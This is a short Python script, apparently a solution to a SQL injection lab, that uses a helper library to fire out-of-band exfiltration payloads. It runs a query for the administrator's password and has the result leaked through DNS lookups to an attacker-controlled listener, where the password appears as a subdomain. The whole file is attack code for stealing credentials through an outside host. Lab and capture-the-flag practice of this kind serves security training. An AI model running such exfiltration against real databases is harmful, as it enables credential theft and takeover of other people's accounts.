#!/usr/bin/env python3
from lib.sqli import oob

EXPR = "SELECT password FROM users WHERE username='administrator'"


def main() -> None:
    args = oob.arg_parser().parse_args()
    fired = oob.solve(args, lambda d: d.oob_exfil(args.listener, EXPR))
    print("fired OOB exfil payload for:", ", ".join(fired) or "(none)")
    print(f"the admin password is the subdomain prefixed to {args.listener}")
    print(f"in the DNS interaction (e.g. <PASSWORD>.{args.listener})")


if __name__ == "__main__":
    main()
